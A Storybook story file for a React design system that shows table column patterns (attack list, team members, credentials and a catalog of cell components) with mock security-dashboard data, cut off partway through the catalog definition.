import type { ReactNode } from 'react';
import type { Meta, StoryFn } from 'storybook-react-rsbuild';
import {
  Avatar,
  AvatarContent,
  AvatarDescription,
  AvatarFallback,
  AvatarImage,
  AvatarName,
} from '../../components/Avatar';
import { Badge } from '../../components/Badge';
import { Button } from '../../components/Button';
import { Code } from '../../components/Code';
import { InlineCodeSnippet } from '../../components/CodeSnippet';
import { Country, CountryFlag, CountryName } from '../../components/Country';
import {
  DropdownMenu,
  DropdownMenuContent,
  DropdownMenuItem,
  DropdownMenuItemText,
  DropdownMenuTrigger,
} from '../../components/DropdownMenu';
import { FormatDateTime } from '../../components/FormatDateTime';
import { FormatDuration } from '../../components/FormatDuration';
import { FormatNumber } from '../../components/FormatNumber';
import { HttpMethod } from '../../components/HttpMethod';
import { Ip, IpAddress, IpCountry, IpPort, IpProvider } from '../../components/Ip';
import { Link } from '../../components/Link';
import { MetricSparkline } from '../../components/Metric';
import { NumericBadge } from '../../components/NumericBadge';
import {
  OverflowList,
  OverflowListMore,
  OverflowListMoreContent,
  OverflowListMoreItems,
  OverflowListMoreTrigger,
} from '../../components/OverflowList';
import {
  OverflowTooltip,
  OverflowTooltipContent,
  OverflowTooltipTrigger,
} from '../../components/OverflowTooltip';
import { ParameterPath } from '../../components/ParameterPath';
import { ResponseCode } from '../../components/ResponseCode';
import { HStack, VStack } from '../../components/Stack';
import { Switch, SwitchControl } from '../../components/Switch';
import type { TableCellContext, TableColumnDef } from '../../components/Table';
import { Table } from '../../components/Table';
import { Tag } from '../../components/Tag';
import { Text } from '../../components/Text';
import {
  ArrowDown,
  ArrowUp,
  Bug,
  Ellipsis,
  Github,
  Google,
  Lock,
  Microsoft,
  Slack,
  TriangleAlert,
} from '../../icons';

/** A portrait for the photo state of Avatar, small enough to live in the file. */
const PHOTO =
  'data:image/jpeg;base64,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';

type AttackStatus = 'blocked' | 'monitored';
type Severity = 'critical' | 'high' | 'medium' | 'low';

interface Attack {
  id: string;
  name: string;
  type: string;
  severity: Severity;
  status: AttackStatus;
  ip: string;
  country: 'US' | 'DE' | 'BR' | 'IN';
  lastSeen: string;
  requests: number;
}

const ATTACKS: Attack[] = [
  {
    id: 'atk_91c2',
    name: 'SQL injection in /api/v2/orders',
    type: 'SQLi',
    severity: 'critical',
    status: 'blocked',
    ip: '203.0.113.24',
    country: 'US',
    lastSeen: '2026-11-04T10:31:39',
    requests: 3624,
  },
  {
    id: 'atk_4be0',
    name: 'Server-side request forgery through the image proxy of the storefront',
    type: 'SSRF',
    severity: 'high',
    status: 'monitored',
    ip: '198.51.100.7',
    country: 'DE',
    lastSeen: '2026-11-04T09:58:02',
    requests: 418,
  },
  {
    id: 'atk_77aa',
    name: 'Path traversal in /files/download',
    type: 'Path traversal',
    severity: 'medium',
    status: 'blocked',
    ip: '192.0.2.146',
    country: 'BR',
    lastSeen: '2026-11-03T22:14:51',
    requests: 59614,
  },
  {
    id: 'atk_0d35',
    name: 'Credential stuffing on /login',
    type: 'Brute force',
    severity: 'low',
    status: 'blocked',
    ip: '203.0.113.201',
    country: 'IN',
    lastSeen: '2026-11-03T18:40:10',
    requests: 12,
  },
];

interface Member {
  id: string;
  name: string;
  roles: string[];
  status: 'active' | 'deactivated';
  lastActive: string | null;
}

const MEMBERS: Member[] = [
  {
    id: 'usr_7f3a91c2',
    name: 'Maria Lopez',
    roles: ['Admin', 'Security analyst', 'API owner', 'Billing'],
    status: 'active',
    lastActive: '2026-11-04T09:12:00',
  },
  {
    id: 'usr_2b81c4d0',
    name: 'Daniel Okafor',
    roles: ['Viewer'],
    status: 'active',
    lastActive: '2026-11-01T17:40:00',
  },
  {
    id: 'usr_c90d17ee',
    name: 'Kenji Watanabe',
    roles: ['Editor', 'Viewer'],
    status: 'deactivated',
    lastActive: '2026-08-19T08:05:00',
  },
];

interface Credential {
  id: string;
  name: string;
  owner: string | null;
  expires: string | null;
  lastUsed: string | null;
  requests: number | null;
}

const CREDENTIALS: Credential[] = [
  {
    id: 'key_a1',
    name: 'CI deploy key',
    owner: 'Maria Lopez',
    expires: '2027-03-01T00:00:00',
    lastUsed: '2026-11-04T09:12:00',
    requests: 1284,
  },
  {
    id: 'key_b2',
    name: 'Terraform provider',
    owner: null,
    expires: null,
    lastUsed: '2026-10-30T11:00:00',
    requests: 0,
  },
  {
    id: 'key_c3',
    name: 'Local testing',
    owner: 'Daniel Okafor',
    expires: '2026-12-31T00:00:00',
    lastUsed: null,
    requests: null,
  },
];

const getId = (row: { id: string }) => row.id;

const meta = {
  title: 'Patterns/Attribute display',
  parameters: {
    // Each story is one table: its own outline is the frame, so the canvas only gives it air.
    layout: 'padded',
    docs: {
      description: {
        component:
          'Use when you add a column to a table and have to choose its cell, its width and what it shows when the value is missing, long or one of many.',
      },
    },
  },
} satisfies Meta;

export default meta;

/**
 * Every cell comes from the attribute catalog, with its width. Only the name grows; the spare
 * room stays on the right.
 */
export const Default: StoryFn = () => {
  const SEVERITY = {
    critical: { label: 'Critical', color: 'red' },
    high: { label: 'High', color: 'w-orange' },
    medium: { label: 'Medium', color: 'yellow' },
    low: { label: 'Low', color: 'slate' },
  } as const;

  const STATUS = {
    blocked: { label: 'Blocked', color: 'red' },
    monitored: { label: 'Monitored', color: 'yellow' },
  } as const;

  const renderName = ({ row }: TableCellContext<Attack, unknown>) => (
    <OverflowTooltip>
      <OverflowTooltipTrigger asChild>
        <Link type='table' size='md' href={`#${row.original.id}`} className='block truncate'>
          {row.original.name}
        </Link>
      </OverflowTooltipTrigger>
      <OverflowTooltipContent>{row.original.name}</OverflowTooltipContent>
    </OverflowTooltip>
  );

  const renderType = ({ row }: TableCellContext<Attack, unknown>) => <Tag>{row.original.type}</Tag>;

  const renderSeverity = ({ row }: TableCellContext<Attack, unknown>) => (
    <Badge color={SEVERITY[row.original.severity].color}>
      {SEVERITY[row.original.severity].label}
    </Badge>
  );

  const renderStatus = ({ row }: TableCellContext<Attack, unknown>) => (
    <Badge variant='dotted' type='secondary' color={STATUS[row.original.status].color}>
      {STATUS[row.original.status].label}
    </Badge>
  );

  const renderIp = ({ row }: TableCellContext<Attack, unknown>) => (
    <Ip>
      <IpCountry code={row.original.country} />
      <IpAddress>{row.original.ip}</IpAddress>
    </Ip>
  );

  const renderLastSeen = ({ row }: TableCellContext<Attack, unknown>) => (
    <FormatDateTime value={row.original.lastSeen} format='datetime' layout='inline' />
  );

  const renderRequests = ({ row }: TableCellContext<Attack, unknown>) => (
    <FormatNumber value={row.original.requests} />
  );

  const columns: TableColumnDef<Attack>[] = [
    {
      accessorKey: 'name',
      header: 'Attack',
      size: 320,
      minSize: 220,
      maxSize: 480,
      cell: renderName,
    },
    {
      accessorKey: 'type',
      header: 'Type',
      size: 180,
      minSize: 130,
      maxSize: 240,
      cell: renderType,
    },
    {
      accessorKey: 'severity',
      header: 'Severity',
      size: 110,
      minSize: 110,
      maxSize: 110,
      cell: renderSeverity,
    },
    {
      accessorKey: 'status',
      header: 'Status',
      size: 140,
      minSize: 140,
      maxSize: 140,
      cell: renderStatus,
    },
    {
      accessorKey: 'ip',
      header: 'IP address',
      size: 168,
      minSize: 120,
      maxSize: 220,
      cell: renderIp,
    },
    {
      accessorKey: 'lastSeen',
      header: 'Last seen',
      size: 200,
      minSize: 160,
      maxSize: 260,
      cell: renderLastSeen,
    },
    {
      accessorKey: 'requests',
      header: 'Requests',
      size: 96,
      minSize: 96,
      maxSize: 96,
      meta: { sortType: 'number' },
      cell: renderRequests,
    },
  ];

  return (
    <Table
      aria-label='Attacks'
      data={ATTACKS}
      columns={columns}
      getRowId={getId}
      stretch={false}
      data-testid='attacks-table'
    />
  );
};

/** Roles fold into "+N" that opens the whole list; the ID copies on click. */
export const People: StoryFn = () => {
  const STATUS = {
    active: { label: 'Active', color: 'green' },
    deactivated: { label: 'Deactivated', color: 'gray' },
  } as const;

  const renderRole = (role: string) => <Tag key={role}>{role}</Tag>;

  const renderMember = ({ row }: TableCellContext<Member, unknown>) => (
    <Avatar size='sm'>
      <AvatarFallback name={row.original.name} />
      <AvatarContent>
        <AvatarName>{row.original.name}</AvatarName>
      </AvatarContent>
    </Avatar>
  );

  const renderRoles = ({ row }: TableCellContext<Member, unknown>) => (
    <OverflowList className='gap-4' items={row.original.roles} itemRenderer={renderRole} />
  );

  const renderStatus = ({ row }: TableCellContext<Member, unknown>) => (
    <Badge variant='dotted' type='secondary' color={STATUS[row.original.status].color}>
      {STATUS[row.original.status].label}
    </Badge>
  );

  const renderLastActive = ({ row }: TableCellContext<Member, unknown>) => (
    <FormatDateTime value={row.original.lastActive} />
  );

  const renderId = ({ row }: TableCellContext<Member, unknown>) => (
    <InlineCodeSnippet code={row.original.id} size='sm' />
  );

  const columns: TableColumnDef<Member>[] = [
    {
      accessorKey: 'name',
      header: 'Name',
      size: 280,
      minSize: 200,
      maxSize: 420,
      cell: renderMember,
    },
    {
      accessorKey: 'roles',
      header: 'Roles',
      size: 256,
      minSize: 200,
      maxSize: 340,
      enableSorting: false,
      cell: renderRoles,
    },
    {
      accessorKey: 'status',
      header: 'Status',
      size: 140,
      minSize: 140,
      maxSize: 140,
      cell: renderStatus,
    },
    {
      accessorKey: 'lastActive',
      header: 'Last active',
      size: 140,
      minSize: 110,
      maxSize: 180,
      cell: renderLastActive,
    },
    { accessorKey: 'id', header: 'User ID', size: 200, minSize: 140, maxSize: 280, cell: renderId },
  ];

  return (
    <Table
      aria-label='Members'
      data={MEMBERS}
      columns={columns}
      getRowId={getId}
      stretch={false}
      data-testid='members-table'
    />
  );
};

/** One em dash for "no value" and "not applicable"; a muted word when the absence is the answer. */
export const EmptyValues: StoryFn = () => {
  const renderName = ({ row }: TableCellContext<Credential, unknown>) => (
    <OverflowTooltip>
      <OverflowTooltipTrigger asChild>
        <Link type='table' size='md' href={`#${row.original.id}`} className='block truncate'>
          {row.original.name}
        </Link>
      </OverflowTooltipTrigger>
      <OverflowTooltipContent>{row.original.name}</OverflowTooltipContent>
    </OverflowTooltip>
  );

  const renderOwner = ({ row }: TableCellContext<Credential, unknown>) =>
    row.original.owner ? (
      <Avatar size='sm'>
        <AvatarFallback name={row.original.owner} />
        <AvatarContent>
          <AvatarName>{row.original.owner}</AvatarName>
        </AvatarContent>
      </Avatar>
    ) : (
      '—'
    );

  const renderExpires = ({ row }: TableCellContext<Credential, unknown>) =>
    row.original.expires ? (
      <FormatDateTime value={row.original.expires} format='date' />
    ) : (
      <Text size='sm' color='secondary'>
        Never
      </Text>
    );

  const renderLastUsed = ({ row }: TableCellContext<Credential, unknown>) => (
    <FormatDateTime value={row.original.lastUsed} />
  );

  const renderRequests = ({ row }: TableCellContext<Credential, unknown>) => (
    <FormatNumber value={row.original.requests} />
  );

  const columns: TableColumnDef<Credential>[] = [
    {
      accessorKey: 'name',
      header: 'Credential',
      size: 320,
      minSize: 220,
      maxSize: 480,
      cell: renderName,
    },
    {
      accessorKey: 'owner',
      header: 'Created by',
      size: 180,
      minSize: 140,
      maxSize: 240,
      cell: renderOwner,
    },
    {
      accessorKey: 'expires',
      header: 'Expires',
      size: 140,
      minSize: 110,
      maxSize: 180,
      cell: renderExpires,
    },
    {
      accessorKey: 'lastUsed',
      header: 'Last used',
      size: 140,
      minSize: 110,
      maxSize: 180,
      cell: renderLastUsed,
    },
    {
      accessorKey: 'requests',
      header: 'Requests',
      size: 96,
      minSize: 96,
      maxSize: 96,
      meta: { sortType: 'number' },
      cell: renderRequests,
    },
  ];

  return (
    <Table
      aria-label='Credentials'
      data={CREDENTIALS}
      columns={columns}
      getRowId={getId}
      stretch={false}
      data-testid='credentials-table'
    />
  );
};

type Growth = 'fixed' | 'content' | 'grow';

interface CatalogColumn {
  id: string;
  /** The attribute, as the catalog names it. */
  name: string;
  /** The component that draws the cell. */
  component: string;
  /** min, recommended, max. */
  width: [number, number, number];
  growth: Growth;
  align?: 'right';
  /** Typical, long, several values, no value, then three more values. */
  cells: ReactNode[];
}

interface CatalogRow {
  id: string;
  label: string;
  /** A second line under the label. */
  hint?: string;
  /** Index in `CatalogColumn.cells`; -1 is the row that names the component. */
  at: number;
}

const CATALOG_ROWS: CatalogRow[] = [
  { id: 'component', label: 'Component', at: -1 },
  { id: 'width', label: 'Width', hint: 'Min · recommended · max', at: -2 },
  { id: 'typical', label: 'Typical', at: 0 },
  { id: 'long', label: 'Long', at: 1 },
  { id: 'several', label: 'Several values', hint: 'Blank: holds one value', at: 2 },
  { id: 'empty', label: 'No value', hint: 'Blank: always set', at: 3 },
  { id: 'more-1', label: 'Another value', at: 4 },
  { id: 'more-2', label: 'Another value', at: 5 },
  { id: 'more-3', label: 'Another value', at: 6 },
];
/** The attribute never holds several values: the cell stays blank. */
const SINGLE = null;
/** The attribute is never empty: the cell stays blank. */
const ALWAYS = null;

/** The seven cells of a column, in the order of the rows. */
const values = (...cells: ReactNode[]) => cells;

type StatusColor = 'green' | 'gray' | 'yellow' | 'blue' | 'red';

const GROWTH_LABEL: Record<Growth, string> = {
  fixed: 'fixed',
  content: 'by content',
  grow: 'grows',
};

/** Where a long component name may wrap: between the words of its name and after `=`. */
const SOFT_BREAK = /(?<=[a-z])(?=[A-Z])|(?<==)/g;

const CATALOG_PINNING = { left: ['variation'] };

/**
 * The whole catalog in one table: a column an attribute at its recommended width, a row a kind
 * of value. The first rows name the component of the cell and the width of the column.
 * Scroll sideways.
 */
export const Catalog: StoryFn = () => {
  /** The "+N more" popover lists the items one a line. */
  const renderMore = () => (
    <OverflowListMore>
      <OverflowListMoreTrigger />
      <OverflowListMoreContent>
        <OverflowListMoreItems className='flex-col items-start' />
      </OverflowListMoreContent>
    </OverflowListMore>
  );

  const renderTag = (label: string) => <Tag key={label}>{label}</Tag>;
  const renderCve = (cve: string) => (
    <Tag key={cve}>
      <Bug />
      {cve}
    </Tag>
  );
  const renderCounted = ([label, count]: [string, number]) => (
    <Tag key={label}>
      {label}
      <span className='text-text-secondary'>· {count}</span>
    </Tag>
  );
  const renderAddress = (address: string) => (
    <Ip key={address}>
      <IpCountry code='US' />
      <IpAddress>{address}</IpAddress>
    </Ip>
  );

  const renderHost = (host: string) => (
    <Code key={host} size='m'>
      {host}
    </Code>
  );

  const renderCountry = (code: 'NL' | 'DE' | 'BR' | 'JP' | 'AE') => (
    <Country key={code} code={code}>
      <CountryFlag />
      <CountryName />
    </Country>
  );

  const renderRowLabel = ({ row }: TableCellContext<CatalogRow, unknown>) => (
    <VStack gap={0} align='stretch'>
      <Text size='sm' color='secondary' truncate>
        {row.original.label}
      </Text>
      {row.original.hint && (
        <Text size='xs' color='secondary' truncate>
          {row.original.hint}
        </Text>
      )}
    </VStack>
  );

  /** The two rows above the values: the component of the cell and the width of the column. */
  const renderSpec = (column: CatalogColumn, at: number) =>
    at === -1 ? (
      <Code size='s' color='secondary'>
        {column.component.replace(SOFT_BREAK, '\u200b')}
      </Code>
    ) : (
      <VStack gap={0} align='stretch'>
        <Text size='sm'>
          {column.growth === 'fixed' ? column.width[1] : column.width.join(' · ')}
        </Text>
        <Text size='xs' color='secondary'>
          {GROWTH_LABEL[column.growth]}
        </Text>
      </VStack>
    );

  const renderRowMenu = () => (
    <DropdownMenu>
      <DropdownMenuTrigger asChild>
        <Button variant='ghost' color='neutral' size='small' aria-label='More'>
          <Ellipsis />
        </Button>
      </DropdownMenuTrigger>
      <DropdownMenuContent>
        <DropdownMenuItem>
          <DropdownMenuItemText>Edit</DropdownMenuItemText>
        </DropdownMenuItem>
        <DropdownMenuItem>
          <DropdownMenuItemText>Duplicate</DropdownMenuItemText>
        </DropdownMenuItem>
      </DropdownMenuContent>
    </DropdownMenu>
  );

  const catalog: CatalogColumn[] = [
    // Master cell
    {
      id: 'name',
      name: 'Object name',
      component: "Link type='table'",
      width: [220, 320, 480],
      growth: 'grow',
      cells: values(
        <VStack gap={0} align='stretch'>
          <OverflowTooltip>
            <OverflowTooltipTrigger asChild>
              <Link type='table' size='md' href='#object' className='block truncate'>
                SQL injection in /orders
              </Link>
            </OverflowTooltipTrigger>
            <OverflowTooltipContent>SQL injection in /orders</OverflowTooltipContent>
          </OverflowTooltip>
        </VStack>,
        <VStack gap={0} align='stretch'>
          <OverflowTooltip>
            <OverflowTooltipTrigger asChild>
              <Link type='table' size='md' href='#object' className='block truncate'>
                Server-side request forgery through the image import endpoint of the partner portal
              </Link>
            </OverflowTooltipTrigger>
            <OverflowTooltipContent>
              Server-side request forgery through the image import endpoint of the partner portal
            </OverflowTooltipContent>
          </OverflowTooltip>
        </VStack>,
        SINGLE,
        ALWAYS,
        <VStack gap={0} align='stretch'>
          <OverflowTooltip>
            <OverflowTooltipTrigger asChild>
              <Link type='table' size='md' href='#object' className='block truncate'>
                Checkout API
              </Link>
            </OverflowTooltipTrigger>
            <OverflowTooltipContent>Checkout API</OverflowTooltipContent>
          </OverflowTooltip>
          <Text size='xs' color='secondary' truncate>
            dep_8f2a91c41
          </Text>
        </VStack>,
        <VStack gap={0} align='stretch'>
          <OverflowTooltip>
            <OverflowTooltipTrigger asChild>
              <Link type='table' size='md' href='#object' className='block truncate'>
                Log requests
              </Link>
            </OverflowTooltipTrigger>
            <OverflowTooltipContent>Log requests</OverflowTooltipContent>
          </OverflowTooltip>
          <Text size='xs' color='secondary' truncate>
            Lua · Organization
          </Text>
        </VStack>,
        <VStack gap={0} align='stretch'>
          <OverflowTooltip>
            <OverflowTooltipTrigger asChild>
              <Link type='table' size='md' href='#object' className='block truncate'>
                Nightly scan
              </Link>
            </OverflowTooltipTrigger>
            <OverflowTooltipContent>Nightly scan</OverflowTooltipContent>
          </OverflowTooltip>
          <Text size='xs' color='secondary' truncate>
            Daily · 02:00 UTC
          </Text>
        </VStack>,
      ),
    },
    {
      id: 'endpoint',
      name: 'Endpoint',
      component: 'HttpMethod + Link',
      width: [260, 360, 540],
      growth: 'grow',
      cells: values(
        <VStack gap={0} align='stretch'>
          <HStack gap={8}>
            <HttpMethod method='GET' />
            <Link type='table' size='md' href='#endpoint' className='block truncate'>
              {'/api/v2/orders/{id}'}
            </Link>
          </HStack>
        </VStack>,
        <VStack gap={0} align='stretch'>
          <HStack gap={8}>
            <HttpMethod method='POST' />
            <Link type='table' size='md' href='#endpoint' className='block truncate'>
              {'/api/v2/customers/{customerId}/payment-methods/{methodId}/verify'}
            </Link>
          </HStack>
        </VStack>,
        SINGLE,
        ALWAYS,
        <VStack gap={0} align='stretch'>
          <HStack gap={8}>
            <HttpMethod method='GET' />
            <Link type='table' size='md' href='#endpoint' className='block truncate'>
              {'/api/v2/orders/{id}'}
            </Link>
          </HStack>
          <Text size='xs' color='secondary' truncate>
            shop.example.com
          </Text>
        </VStack>,
        <VStack gap={0} align='stretch'>
          <HStack gap={8}>
            <HttpMethod method='PUT' />
            <Link type='table' size='md' href='#endpoint' className='block truncate'>
              /cart
            </Link>
          </HStack>
          <Text size='xs' color='secondary' truncate>
            shop.example.com
          </Text>
        </VStack>,
        <VStack gap={0} align='stretch'>
          <HStack gap={8}>
            <HttpMethod method='DELETE' />
            <Link type='table' size='md' href='#endpoint' className='block truncate'>
              {'/users/{id}'}
            </Link>
          </HStack>
          <Text size='xs' color='secondary' truncate>
            admin.example.com
          </Text>
        </VStack>,
      ),
    },
    {
      id: 'user',
      name: 'Person',
      component: "Avatar size='sm'",
      width: [200, 280, 420],
      growth: 'grow',
      cells: values(
        <Avatar size='sm'>
          <AvatarImage src={PHOTO} />
          <AvatarFallback name='Alex Morgan' />
          <AvatarContent>
            <AvatarName>Alex Morgan</AvatarName>
          </AvatarContent>
        </Avatar>,
        <Avatar size='sm'>
          <AvatarFallback name='Maximilian Alexander von Hohenberg-Schwarzenfeld' />
          <AvatarContent>
            <AvatarName>Maximilian Alexander von Hohenberg-Schwarzenfeld</AvatarName>
          </AvatarContent>
        </Avatar>,
        SINGLE,
        ALWAYS,
        <Avatar size='sm'>
          <AvatarFallback name='Dev Patel' />
          <AvatarContent>
            <AvatarName>Dev Patel</AvatarName>
          </AvatarContent>
        </Avatar>,
        <Avatar size='sm'>
          <AvatarFallback name='Sara Lind' />
          <AvatarContent>
